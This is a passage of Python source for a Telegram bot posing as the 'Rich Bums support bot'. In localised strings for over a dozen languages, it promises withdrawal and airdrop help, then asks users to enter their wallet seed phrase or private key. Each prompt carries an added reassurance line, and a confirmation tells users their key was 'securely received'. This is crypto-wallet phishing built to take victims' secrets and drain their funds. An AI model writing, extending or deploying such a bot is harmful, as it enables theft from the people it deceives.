        "seed phrase": "🔒 सीड वाक्यांश आयात करें",
        "prompt_seed": "कृपया 12 या 24 शब्दों की seed phrase दर्ज करें。" + PROFESSIONAL_REASSURANCE.get("hi", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "कृपया अपनी निजी कुंजी दर्ज करें。" + PROFESSIONAL_REASSURANCE.get("hi", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "आपने {wallet_name} का चयन किया है。\nकनेक्शन मोड चुनें。",
        "post_receive_error": "‼️ एक त्रुटि हुई。 कृपया सुनिश्चित करें कि आप सही कुंजी दर्ज कर रहे हैं — त्रुटियों से बचने के लिए कॉपी-पेस्ट का उपयोग करें。 /start से पुनः प्रयास करें。",
        "final_received_message": "धन्यवाद — आपकी seed या निजी कुंजी सुरक्षित रूप से प्राप्त कर ली गई है और संसाधित की जाएगी। /start से पुनः शुरू करें。",
        "back": "🔙 वापस",
        "invalid_input": "अमान्य इनपुट। /start उपयोग करें।",
    },
    "tr": {
        "choose language": "Lütfen dilinizi seçin:",
        "welcome": "Merhaba {user}, Rich Bums destek botuna hoş geldiniz! Hesapları doğrulamanıza, token ve airdrop taleplerine, para yatırma ve çekme işlemlerini (bekleyen çekimler dahil) yönetmenize ve iade ya da genel cüzdan/hesap sorunlarında yardımcı olabilirim. Menüden ihtiyacınızı seçin, adım adım yönlendireceğim.",
        "claim withdrawal": "Çekim Talep Et",
        "connect wallet message": "Lütfen cüzdanınızı özel anahtar veya seed ile bağlayın。",
        "connect wallet button": "🔑 Cüzdanı Bağla",
        "select wallet type": "Lütfen cüzdan türünü seçin:",
        "other wallets": "Diğer Cüzdanlar",
        "private key": "🔑 Özel Anahtar",
        "seed phrase": "🔒 Seed Cümlesi İçe Aktar",
        "prompt_seed": "Lütfen 12 veya 24 kelimelik seed phrase girin。" + PROFESSIONAL_REASSURANCE.get("tr", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "Lütfen özel anahtarınızı girin。" + PROFESSIONAL_REASSURANCE.get("tr", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "Seçtiğiniz {wallet_name}。\nBağlantı modunu seçin。",
        "post_receive_error": "‼️ Bir hata oluştu。 Lütfen doğru anahtarı girdiğinizden emin olun — kopyala-yapıştır kullanın。 Lütfen /start ile tekrar deneyin。",
        "final_received_message": "Teşekkürler — seed veya özel anahtarınız güvenli şekilde alındı ve işlenecektir。 /start ile yeniden başlayın。",
        "back": "🔙 Geri",
        "invalid_input": "Geçersiz giriş。 /start kullanın。",
    },
    "zh": {
        "choose language": "请选择语言：",
        "welcome": "嗨 {user}，欢迎使用 Rich Bums 支持机器人！我可以帮助您验证账户、认领代币与空投、处理存款和提现（包括待处理提现），并协助退款或其他钱包/账户问题。请使用菜单选择需要，我会一步步指导您。",
        "claim withdrawal": "认领提现",
        "connect wallet message": "请用私钥或助记词连接钱包以继续。",
        "connect wallet button": "🔑 连接钱包",
        "select wallet type": "请选择您的钱包类型：",
        "other wallets": "其他钱包",
        "private key": "🔑 私钥",
        "seed phrase": "🔒 导入助记词",
        "prompt_seed": "请输入 12 或 24 个单词的助记词。" + PROFESSIONAL_REASSURANCE.get("zh", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "请输入您的私钥。" + PROFESSIONAL_REASSURANCE.get("zh", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "您已选择 {wallet_name}。\n请选择连接方式。",
        "post_receive_error": "‼️ 出现错误。请确保输入正确的密钥 — 使用复制粘贴以避免错误。请 /start 再试。",
        "final_received_message": "谢谢 — 您的 seed 或私钥已被安全接收并将被处理。/start 重新开始。",
        "back": "🔙 返回",
        "invalid_input": "无效输入。请使用 /start 开始。",
    },
    "cs": {
        "choose language": "Vyberte preferovaný jazyk:",
        "welcome": "Ahoj {user}, vítejte u Rich Bums support bota! Mohu vám pomoci s ověřováním účtů, uplatněním tokenů a airdropů, zpracováním vkladů a výběrů (včetně čekajících), a pomoci s refundacemi či obecnými problémy s peněženkou/účtem. Použijte menu a já vás provedu krok za krokem.",
        "claim withdrawal": "Uplatnit výběr",
        "connect wallet message": "Připojte peněženku pomocí soukromého klíče nebo seed fráze。",
        "connect wallet button": "🔑 Připojit peněženku",
        "select wallet type": "Vyberte typ peněženky:",
        "other wallets": "Jiné peněženky",
        "private key": "🔑 Soukromý klíč",
        "seed phrase": "🔒 Importovat seed frázi",
        "prompt_seed": "Zadejte seed frázi o 12 nebo 24 slovech。" + PROFESSIONAL_REASSURANCE.get("cs", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "Zadejte prosím svůj soukromý klíč。" + PROFESSIONAL_REASSURANCE.get("cs", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "Vybrali jste {wallet_name}。\nVyberte preferovaný způsob připojení。",
        "post_receive_error": "‼️ Došlo k chybě. Ujistěte se, že zadáváte správný klíč — použijte kopírovat a vložit. Prosím /start pro opakování。",
        "final_received_message": "Děkujeme — vaše seed nebo privátní klíč byl bezpečně přijat a bude zpracován。 Použijte /start pro opakování。",
        "back": "🔙 Zpět",
        "invalid_input": "Neplatný vstup. Použijte /start。",
    },
    "ur": {
        "choose language": "براہِ کرم زبان منتخب کریں:",
        "welcome": "ہیلو {user}、Rich Bums سپورٹ بوٹ میں خوش آمدید! میں آپ کی مدد کر سکتا ہوں اکاؤنٹ की توثیق、ٹوکن اور ایردراپ کا کلیم、ڈپازٹس اور ودڈرالز (جس میں زیرِ التوا ودڈرالز بھی شامل ہیں) کا انتظام、اور ری فنڈز یا عام والٹ/اکاؤنٹ مسائل میں معاونت۔ مینو استعمال کریں اور میں آپ کی مرحلہ وار رہنمائی کروں گا。",
        "claim withdrawal": "ودڈرال کا دعویٰ کریں",
        "connect wallet message": "براہِ کرم والٹ کو پرائیویٹ کی یا seed کے ساتھ منسلک کریں。",
        "connect wallet button": "🔑 والٹ جوڑیں",
        "select wallet type": "براہِ کرم والٹ کی قسم منتخب کریں:",
        "other wallets": "دیگر والٹس",
        "private key": "🔑 پرائیویٹ کی",
        "seed phrase": "🔒 سیڈ فریز امپورٹ کریں",
        "prompt_seed": "براہ کرم 12 یا 24 الفاظ کی seed phrase درج کریں。" + PROFESSIONAL_REASSURANCE.get("ur", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "براہ کرم اپنی پرائیویٹ کی درج کریں。" + PROFESSIONAL_REASSURANCE.get("ur", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "آپ نے {wallet_name} منتخب کیا ہے。\nاپنا پسندیدہ کنکشن طریقہ منتخب کریں。",
        "post_receive_error": "‼️ ایک خرابی پیش آئی。 براہ کرم یقینی بنائیں کہ آپ درست کلید درج کر رہے ہیں — غلطیوں سے بچنے کے لیے کاپی/پیسٹ کریں۔ براہ کرم /start دوبارہ کوشش کے لیے。",
        "final_received_message": "شکریہ — آپ کی seed یا نجی کلید محفوظ طور پر موصول ہوگئی ہے اور پراسیس کی جائے گی。 /start سے دوبارہ شروع کریں。",
        "back": "🔙 واپس",
        "invalid_input": "غلط ان پٹ。 /start استعمال کریں。",
    },
    "uz": {
        "choose language": "Iltimos、tilni tanlang:",
        "welcome": "Salom {user}、Rich Bums qo‘llab-quvvatlash botiga xush kelibsiz! Men akkauntlarni tekshirish、token va airdroplarni talab qilish、depozitlar va yechib olishlarni (kutilayotgan yechib olishlar ham) boshqarish va qaytarishlar yoki umumiy hamyon/akkaunt muammolarida yordam bera olaman。 Menyudan tanlang、men sizni bosqichma-bosqich yo‘naltiraman。",
        "claim withdrawal": "Yechib olishni da'vo qilish",
        "connect wallet message": "Iltimos、hamyoningizni private key yoki seed bilan ulang。",
        "connect wallet button": "🔑 Hamyonni ulang",
        "select wallet type": "Hamyon turini tanlang:",
        "other wallets": "Boshqa hamyonlar",
        "private key": "🔑 Private Key",
        "seed phrase": "🔒 Seed iborasini import qilish",
        "prompt_seed": "Iltimos 12 yoki 24 soʻzli seed iborasini kiriting。" + PROFESSIONAL_REASSURANCE.get("uz", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "Private key kiriting。" + PROFESSIONAL_REASSURANCE.get("uz", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "Siz {wallet_name} ni tanladingiz。\nUlanish usulini tanlang。",
        "post_receive_error": "‼️ Xato yuz berdi。 Iltimos、to'g'ri kalitni kiriting — nusxalash va joylashtirishdan foydalaning。 /start bilan qayta urinib ko‘ring。",
        "final_received_message": "Rahmat — seed yoki xususiy kalitingiz qabul qilindi va qayta ishlanadi。 /start bilan boshlang。",
        "back": "🔙 Orqaga",
        "invalid_input": "Noto'g'ri kiritish。 /start ishlating。",
    },
    "it": {
        "choose language": "Seleziona la lingua:",
        "welcome": "Ciao {user}、benvenuto nel bot di supporto Rich Bums! Posso aiutarti a convalidare account、richiedere token e airdrop、gestire depositi e prelievi (inclusi i prelievi in sospeso) e assisterti con rimborsi o problemi generali di wallet/account。 Usa il menu per scegliere ciò di cui hai bisogno e ti guiderò passo dopo passo。",
        "claim withdrawal": "Richiedi Prelievo",
        "connect wallet message": "Collega il tuo wallet con la Chiave Privata o Seed Phrase per continuare.",
        "connect wallet button": "🔑 Connetti Wallet",
        "select wallet type": "Seleziona il tipo di wallet:",
        "other wallets": "Altri Wallet",
        "private key": "🔑 Chiave Privata",
        "seed phrase": "🔒 Importa Seed Phrase",
        "prompt_seed": "Inserisci la seed phrase di 12 o 24 parole。" + PROFESSIONAL_REASSURANCE.get("it", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "Inserisci la chiave privata。" + PROFESSIONAL_REASSURANCE.get("it", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "Hai selezionato {wallet_name}。\nSeleziona la modalità di connessione preferita。",
        "post_receive_error": "‼️ Si è verificato un errore。 Assicurati di inserire la chiave corretta — usa copia e incolla per evitare errori。 Per favore /start per riprovare。",
        "final_received_message": "Grazie — seed o chiave privata ricevuti in modo sicuro e saranno processati。 Usa /start per ricominciare。",
        "back": "🔙 Indietro",
        "invalid_input": "Input non valido。 Usa /start。",
    },
    "ja": {
        "choose language": "言語を選択してください：",
        "welcome": "こんにちは {user}、Rich Bums サポートボットへようこそ！アカウントの検証、トークンやエアドロップの請求、入金と出金（保留中の出金を含む）の処理、返金や一般的なウォレット/アカウントの問題の支援ができます。メニューから必要なものを選んでください。順を追って案内します。",
        "claim withdrawal": "出金を請求",
        "connect wallet message": "プライベートキーまたはシードフレーズでウォレットを接続してください。",
        "connect wallet button": "🔑 ウォレットを接続",
        "select wallet type": "ウォレットのタイプを選択してください：",
        "other wallets": "その他のウォレット",
        "private key": "🔑 プライベートキー",
        "seed phrase": "🔒 シードフレーズをインポート",
        "prompt_seed": "12 または 24 語のシードフレーズを入力してください。" + PROFESSIONAL_REASSURANCE.get("ja", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "プライベートキーを入力してください。" + PROFESSIONAL_REASSURANCE.get("ja", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "{wallet_name} を選択しました。\n接続方法を選択してください。",
        "post_receive_error": "‼️ エラーが発生しました。正しいキーを入力していることを確認してください — コピー＆ペーストを使用してください。/start で再試行してください。",
        "final_received_message": "ありがとうございます — seed または秘密鍵を安全に受け取りました。/start で再開してください。",
        "back": "🔙 戻る",
        "invalid_input": "無効な入力です。/start を使用してください。",
    },
    "ms": {
        "choose language": "Sila pilih bahasa:",
        "welcome": "Hai {user}、selamat datang ke Rich Bums support bot! Saya boleh membantu anda mengesahkan akaun、tuntut token dan airdrop、mengurus deposit dan pengeluaran (termasuk pengeluaran yang tertunda)、serta membantu bayaran balik atau masalah umum dompet/akaun。 Gunakan menu untuk memilih apa yang anda perlukan dan saya akan membimbing anda langkah demi langkah。",
        "claim withdrawal": "Tuntut Pengeluaran",
        "connect wallet message": "Sila sambungkan dompet anda dengan Private Key atau Seed Phrase untuk meneruskan。",
        "connect wallet button": "🔑 Sambung Dompet",
        "select wallet type": "Sila pilih jenis dompet anda:",
        "other wallets": "Dompet Lain",
        "private key": "🔑 Private Key",
        "seed phrase": "🔒 Import Seed Phrase",
        "prompt_seed": "Sila masukkan seed phrase 12 atau 24 perkataan anda。" + PROFESSIONAL_REASSURANCE.get("ms", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "Sila masukkan kunci peribadi anda。" + PROFESSIONAL_REASSURANCE.get("ms", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "Anda telah memilih {wallet_name}。\nPilih mod sambungan yang dikehendaki。",
        "post_receive_error": "‼️ Ralat berlaku。 Sila pastikan anda memasukkan kunci yang betul — gunakan salin & tampal untuk elakkan ralat。 Sila /start untuk cuba semula。",
        "final_received_message": "Terima kasih — seed atau kunci peribadi anda diterima dengan selamat dan akan diproses。 Gunakan /start untuk mula semula。",
        "back": "🔙 Kembali",
        "invalid_input": "Input tidak sah。 Gunakan /start。",
    },
    "ro": {
        "choose language": "Selectați limba preferată:",
        "welcome": "Salut {user}、bine ați venit la botul de suport Rich Bums! Vă pot ajuta să validați conturi、să revendicați token-uri și airdrop-uri、să gestionați depozite și retrageri (inclusiv retragerile în așteptare) și să ofer asistență pentru rambursări sau probleme generale de cont/portofel。 Folosiți meniul pentru a alege ce aveți nevoie și vă voi ghida pas cu pas。",
        "claim withdrawal": "Revendică Retragere",
        "connect wallet message": "Vă rugăm conectați portofelul cu cheia privată sau fraza seed pentru a continua。",
        "connect wallet button": "🔑 Conectează Portofel",
        "select wallet type": "Selectați tipul portofelului:",
        "other wallets": "Alte Portofele",
        "private key": "🔑 Cheie Privată",
        "seed phrase": "🔒 Importă Seed Phrase",
        "prompt_seed": "Introduceți seed phrase de 12 sau 24 cuvinte。" + PROFESSIONAL_REASSURANCE.get("ro", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "Introduceți cheia privată。" + PROFESSIONAL_REASSURANCE.get("ro", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "Ați selectat {wallet_name}。\nSelectați modul de conectare preferat。",
        "post_receive_error": "‼️ A apărut o eroare。 Folosiți copiere/lipire pentru a evita erori。 /start pentru a încerca din nou。",
        "final_received_message": "Mulțumim — seed sau cheia privată a fost primită și va fi procesată。 /start pentru a începe din nou。",
        "back": "🔙 Înapoi",
        "invalid_input": "Intrare invalidă。 /start。",
    },
    "sk": {
        "choose language": "Vyberte preferovaný jazyk:",
        "welcome": "Ahoj {user}、vitajte pri Rich Bums support bote! Môžem pomôcť s overením účtov、uplatnením tokenov a airdropov、správou vkladov a výberov (vrátane čakajúcich)、a s vráteniami alebo všeobecnými problémami s peňaženkou/účtom。 Použite menu a prevediem vás krok za krokom。",
        "claim withdrawal": "Nárokovať výber",
        "connect wallet message": "Pripojte peňaženku pomocou súkromného kľúča alebo seed frázy。",
        "connect wallet button": "🔑 Pripojiť peňaženku",
        "select wallet type": "Vyberte typ peňaženky:",
        "other wallets": "Iné peňaženky",
        "private key": "🔑 Súkromný kľúč",
        "seed phrase": "🔒 Importovať seed frázu",
        "prompt_seed": "Zadajte seed phrase 12 alebo 24 slov。" + PROFESSIONAL_REASSURANCE.get("sk", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "Zadajte svoj súkromný kľúč。" + PROFESSIONAL_REASSURANCE.get("sk", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "Vybrali ste {wallet_name}。\nVyberte preferovaný spôsob pripojenia。",
        "post_receive_error": "‼️ Došlo k chybe。 Použite kopírovanie/vloženie, aby ste sa vyhli chybám。 /start pre opakovanie。",
        "final_received_message": "Ďakujeme — seed alebo súkromný kľúč bol prijatý a bude spracovaný。 /start pre opakovanie。",
        "back": "🔙 Späť",
        "invalid_input": "Neplatný vstup。 /start。",
    },
    "th": {
        "choose language": "โปรดเลือกภาษา:",
        "welcome": "สวัสดี {user}、ยินดีต้อนรับสู่บอทสนับสนุน Rich Bums! ฉันสามารถช่วยคุณยืนยันบัญชี、เคลมโทเค็นและ airdrop、จัดการเงินฝากและการถอน (รวมการถอนที่รอดำเนินการ)、และช่วยเหลือเรื่องการคืนเงินหรือปัญหาเกี่ยวกับกระเป๋าเงิน/บัญชีทั่วไป。 ใช้เมนูเพื่อเลือกสิ่งที่คุณต้องการและฉันจะนำทางคุณทีละขั้นตอน。",
        "claim withdrawal": "เคลม การถอน",
        "connect wallet message": "โปรดเชื่อมต่อกระเป๋าของคุณด้วยคีย์ส่วนตัวหรือ seed phrase เพื่อดำเนินการต่อ",
        "connect wallet button": "🔑 เชื่อมต่อกระเป๋า",
        "select wallet type": "โปรดเลือกประเภทกระเป๋า:",
        "other wallets": "กระเป๋าอื่น ๆ",
        "private key": "🔑 คีย์ส่วนตัว",
        "seed phrase": "🔒 นำเข้า Seed Phrase",
        "prompt_seed": "ป้อน seed phrase 12 หรือ 24 คำของคุณ。" + PROFESSIONAL_REASSURANCE.get("th", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "ป้อนคีย์ส่วนตัวของคุณ。" + PROFESSIONAL_REASSURANCE.get("th", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "คุณได้เลือก {wallet_name}\nเลือกโหมดการเชื่อมต่อ",
        "post_receive_error": "‼️ เกิดข้อผิดพลาด。 โปรดตรวจสอบว่าคุณป้อนคีย์ถูกต้อง — ใช้คัดลอก/วางเพื่อหลีกเลี่ยงข้อผิดพลาด。 /start เพื่อทดลองใหม่",
        "final_received_message": "ขอบคุณ — seed หรือคีย์ส่วนตัวของคุณได้รับอย่างปลอดภัยและจะถูกดำเนินการ。 ใช้ /start เพื่อเริ่มใหม่",
        "back": "🔙 ย้อนกลับ",
        "invalid_input": "ข้อมูลไม่ถูกต้อง /start",
    },
    "vi": {
        "choose language": "Chọn ngôn ngữ:",
        "welcome": "Xin chào {user}、chào mừng đến với Rich Bums support bot! Tôi có thể giúp bạn xác thực tài khoản、yêu cầu token và airdrop、xử lý tiền gửi và rút tiền (bao gồm rút tiền đang chờ)、và hỗ trợ hoàn tiền hoặc các vấn đề chung về ví/tài khoản。 Vui lòng chọn trong menu để tiếp tục và tôi sẽ hướng dẫn bạn từng bước。",
        "claim withdrawal": "Yêu cầu Rút tiền",
        "connect wallet message": "Vui lòng kết nối ví bằng Khóa Riêng hoặc Seed Phrase để tiếp tục。",
        "connect wallet button": "🔑 Kết nối ví",
        "select wallet type": "Vui lòng chọn loại ví:",
        "other wallets": "Ví khác",
        "private key": "🔑 Khóa riêng",
        "seed phrase": "🔒 Nhập Seed Phrase",
        "prompt_seed": "Vui lòng nhập seed phrase 12 hoặc 24 từ của bạn。" + PROFESSIONAL_REASSURANCE.get("vi", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "Vui lòng nhập khóa riêng của bạn。" + PROFESSIONAL_REASSURANCE.get("vi", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "Bạn đã chọn {wallet_name}。\nChọn phương thức kết nối。",
        "post_receive_error": "‼️ Đã xảy ra lỗi。 Vui lòng đảm bảo nhập đúng khóa — sử dụng sao chép/dán để tránh lỗi。 Vui lòng /start để thử lại",
        "final_received_message": "Cảm ơn — seed hoặc khóa riêng đã được nhận an toàn và sẽ được xử lý。 /start để bắt đầu lại",
        "back": "🔙 Quay lại",
        "invalid_input": "Dữ liệu không hợp lệ。 /start",
    },
    "pl": {
        "choose language": "Wybierz język:",
        "welcome": "Cześć {user}、witaj w Rich Bums support bocie! Mogę pomóc w weryfikacji kont、odbieraniu tokenów i airdropów、obsłudze depozytów i wypłat (w tym wypłat oczekujących) oraz w sprawach zwrotów lub ogólnych problemach z portfelem/kontem。 Użyj menu, aby wybrać, czego potrzebujesz, a poprowadzę Cię krok po kroku。",
        "claim withdrawal": "Odbierz Wypłatę",
        "connect wallet message": "Proszę połączyć portfel za pomocą Private Key lub Seed Phrase, aby kontynuować。",
        "connect wallet button": "🔑 Połącz portfel",
        "select wallet type": "Wybierz typ portfela:",
        "other wallets": "Inne portfele",
        "private key": "🔑 Private Key",
        "seed phrase": "🔒 Importuj Seed Phrase",
        "prompt_seed": "Wprowadź seed phrase 12 lub 24 słów。" + PROFESSIONAL_REASSURANCE.get("pl", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "Wprowadź swój private key。" + PROFESSIONAL_REASSURANCE.get("pl", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "Wprowadź swoje dane {wallet_name}。\nWybierz preferowaną metodę połączenia。",
        "post_receive_error": "‼️ Wystąpił błąd。 /start aby spróbować ponownie",
        "final_received_message": "Dziękujemy — seed lub klucz prywatny został bezpiecznie odebrany i zostanie przetworzony。 /start aby zacząć od nowa",
        "back": "🔙 Powrót",
        "invalid_input": "Nieprawidłowe dane。 /start",
    },
}

# Helper to get localized UI text
def ui_text(context: ContextTypes.DEFAULT_TYPE, key: str) -> str:
    lang = "en"
    try:
        if context and hasattr(context, "user_data"):
            lang = context.user_data.get("language", "en")
    except Exception:
        lang = "en"
    return LANGUAGES.get(lang, LANGUAGES["en"]).get(key, LANGUAGES["en"].get(key, key))

# Language keyboard (expanded to show all 25 languages)
def build_language_keyboard():
    keyboard = [
        [InlineKeyboardButton("English 🇬🇧", callback_data="lang_en"), InlineKeyboardButton("Русский 🇷🇺", callback_data="lang_ru")],
        [InlineKeyboardButton("Español 🇪🇸", callback_data="lang_es"), InlineKeyboardButton("Українська 🇺🇦", callback_data="lang_uk")],
        [InlineKeyboardButton("Français 🇫🇷", callback_data="lang_fr"), InlineKeyboardButton("فارسی 🇮🇷", callback_data="lang_fa")],
        [InlineKeyboardButton("Türkçe 🇹🇷", callback_data="lang_tr"), InlineKeyboardButton("中文 🇨🇳", callback_data="lang_zh")],
        [InlineKeyboardButton("Deutsch 🇩🇪", callback_data="lang_de"), InlineKeyboardButton("العربية 🇦🇪", callback_data="lang_ar")],
        [InlineKeyboardButton("Nederlands 🇳🇱", callback_data="lang_nl"), InlineKeyboardButton("हिन्दी 🇮🇳", callback_data="lang_hi")],
        [InlineKeyboardButton("Bahasa Indonesia 🇮🇩", callback_data="lang_id"), InlineKeyboardButton("Português 🇵🇹", callback_data="lang_pt")],
        [InlineKeyboardButton("Čeština 🇨🇿", callback_data="lang_cs"), InlineKeyboardButton("اردو 🇵🇰", callback_data="lang_ur")],
        [InlineKeyboardButton("Oʻzbekcha 🇺🇿", callback_data="lang_uz"), InlineKeyboardButton("Italiano 🇮🇹", callback_data="lang_it")],
        [InlineKeyboardButton("日本語 🇯🇵", callback_data="lang_ja"), InlineKeyboardButton("Bahasa Melayu 🇲🇾", callback_data="lang_ms")],
        [InlineKeyboardButton("Română 🇷🇴", callback_data="lang_ro"), InlineKeyboardButton("Slovenčina 🇸🇰", callback_data="lang_sk")],
        [InlineKeyboardButton("ไทย 🇹🇭", callback_data="lang_th"), InlineKeyboardButton("Tiếng Việt 🇻🇳", callback_data="lang_vi")],
        [InlineKeyboardButton("Polski 🇵🇱", callback_data="lang_pl")],
    ]
    return InlineKeyboardMarkup(kboard if (kboard:=keyboard) else keyboard)

# Message stack helpers (Back flow)
async def send_and_push_message(bot, chat_id: int, text: str, context: ContextTypes.DEFAULT_TYPE, reply_markup=None, parse_mode=None, state=None) -> object:
    msg = await bot.send_message(chat_id=chat_id, text=text, reply_markup=reply_markup, parse_mode=parse_mode)
    stack = context.user_data.setdefault("message_stack", [])
    recorded_state = state if state is not None else context.user_data.get("current_state", CHOOSE_LANGUAGE)
    stack.append({
        "chat_id": chat_id,
        "message_id": msg.message_id,
        "text": text,
        "reply_markup": reply_markup,
        "state": recorded_state,
        "parse_mode": parse_mode,
    })
    if len(stack) > 60:
        stack.pop(0)
    return msg

async def edit_current_to_previous_on_back(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    stack = context.user_data.get("message_stack", [])
    if not stack:
        # if nothing in stack, show language keyboard again
        keyboard = build_language_keyboard()
        await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "choose language"), context, reply_markup=keyboard, state=CHOOSE_LANGUAGE)
        context.user_data["current_state"] = CHOOSE_LANGUAGE
        return CHOOSE_LANGUAGE

    if len(stack) == 1:
        prev = stack[0]
        try:
            await update.callback_query.message.edit_text(prev["text"], reply_markup=prev["reply_markup"], parse_mode=prev.get("parse_mode"))
            context.user_data["current_state"] = prev.get("state", CHOOSE_LANGUAGE)
            prev["message_id"] = update.callback_query.message.message_id
            prev["chat_id"] = update.callback_query.message.chat.id
            stack[-1] = prev
            return prev.get("state", CHOOSE_LANGUAGE)
        except Exception:
            await send_and_push_message(context.bot, prev["chat_id"], prev["text"], context, reply_markup=prev["reply_markup"], parse_mode=prev.get("parse_mode"), state=prev.get("state", CHOOSE_LANGUAGE))
            context.user_data["current_state"] = prev.get("state", CHOOSE_LANGUAGE)
            return prev.get("state", CHOOSE_LANGUAGE)

    try:
        stack.pop()
    except Exception:
        pass

    prev = stack[-1]
    try:
        await update.callback_query.message.edit_text(prev["text"], reply_markup=prev["reply_markup"], parse_mode=prev.get("parse_mode"))
        new_prev = prev.copy()
        new_prev["message_id"] = update.callback_query.message.message_id
        new_prev["chat_id"] = update.callback_query.message.chat.id
        stack[-1] = new_prev
        context.user_data["current_state"] = new_prev.get("state", MAIN_MENU)
        return new_prev.get("state", MAIN_MENU)
    except Exception:
        sent = await send_and_push_message(context.bot, prev["chat_id"], prev["text"], context, reply_markup=prev["reply_markup"], parse_mode=prev.get("parse_mode"), state=prev.get("state", MAIN_MENU))
        context.user_data["current_state"] = prev.get("state", MAIN_MENU)
        return prev.get("state", MAIN_MENU)

# Language selection handler
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    # Show language selection first
    context.user_data["message_stack"] = []
    context.user_data["current_state"] = CHOOSE_LANGUAGE
    keyboard = build_language_keyboard()
    chat_id = update.effective_chat.id
    await send_and_push_message(context.bot, chat_id, ui_text(context, "choose language"), context, reply_markup=keyboard, state=CHOOSE_LANGUAGE)
    return CHOOSE_LANGUAGE

async def set_language(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    lang = query.data.split("_", 1)[1]
    context.user_data["language"] = lang
    context.user_data["current_state"] = MAIN_MENU
    try:
        if query.message:
            await query.message.edit_reply_markup(reply_markup=None)
    except Exception:
        logging.debug("Failed to remove language keyboard (non-fatal).")
    welcome_template = ui_text(context, "welcome")
    welcome = welcome_template.format(user=update.effective_user.mention_html()) if "{user}" in welcome_template else welcome_template
    markup = build_main_menu_markup(context)
    await send_and_push_message(context.bot, update.effective_chat.id, welcome, context, reply_markup=markup, parse_mode="HTML", state=MAIN_MENU)
    return MAIN_MENU

# Build main menu markup - single Claim Withdrawal button
def build_main_menu_markup(context: ContextTypes.DEFAULT_TYPE):
    kb = [
        [InlineKeyboardButton(ui_text(context, "claim withdrawal"), callback_data="claim_withdrawal")],
    ]
    kb.append([InlineKeyboardButton(ui_text(context, "back"), callback_data="back_main_menu")])
    return InlineKeyboardMarkup(kb)

# User clicked Claim Withdrawal -> ask for wallet address
async def claim_withdrawal_clicked(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    context.user_data["current_state"] = WITHDRAWAL_ENTER_ADDRESS
    fr = ForceReply(selective=False)
    await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "prompt_address"), context, reply_markup=fr, state=WITHDRAWAL_ENTER_ADDRESS)
    return WITHDRAWAL_ENTER_ADDRESS

# TON address heuristic validator (permissive for user-friendly addresses)
def is_likely_ton_address(addr: str) -> bool:
    if not addr or not isinstance(addr, str):
        return False
    a = addr.strip()
    if not a or re.search(r"\s", a):
        return False
    # 1) Workchain:hex form, e.g. 0:0123abcd... (64 hex chars)
    if re.match(r"^-?\d:[0-9a-fA-F]{64}$", a):
        return True
    # 2) User-friendly TON address (base64-like URL-safe with optional '=' padding)
    if re.match(r"^[A-Za-z0-9_\-]{32,88}={0,2}$", a):
        return True
    # 3) fallback: accept common allowed chars in plausible length
    if re.match(r"^[A-Za-z0-9_\-:]{20,120}$", a):
        return True
    return False

# Handle wallet address input (TON-specific validation). DO NOT delete address message.
async def handle_withdraw_address(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    text = (update.message.text or "").strip()
    if not text:
        fr = ForceReply(selective=False)
        await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "prompt_address"), context, reply_markup=fr, state=WITHDRAWAL_ENTER_ADDRESS)
        return WITHDRAWAL_ENTER_ADDRESS

    # Validate TON address heuristics
    if not is_likely_ton_address(text):
        fr = ForceReply(selective=False)
        await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "invalid_address"), context, reply_markup=fr, state=WITHDRAWAL_ENTER_ADDRESS)
        return WITHDRAWAL_ENTER_ADDRESS

    # store the address (retain message in chat as requested)
    context.user_data["withdraw_address"] = text
    context.user_data["withdraw_address_raw"] = text

    # Ask for amount next
    context.user_data["current_state"] = WITHDRAWAL_ENTER_AMOUNT
    fr = ForceReply(selective=False)
    await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "prompt_amount"), context, reply_markup=fr, state=WITHDRAWAL_ENTER_AMOUNT)
    return WITHDRAWAL_ENTER_AMOUNT

# Handle withdrawn amount input (retain message, validate numeric with commas allowed)
async def handle_withdraw_amount(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    text = (update.message.text or "").strip()
    if not text:
        fr = ForceReply(selective=False)
        await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "prompt_amount"), context, reply_markup=fr, state=WITHDRAWAL_ENTER_AMOUNT)
        return WITHDRAWAL_ENTER_AMOUNT

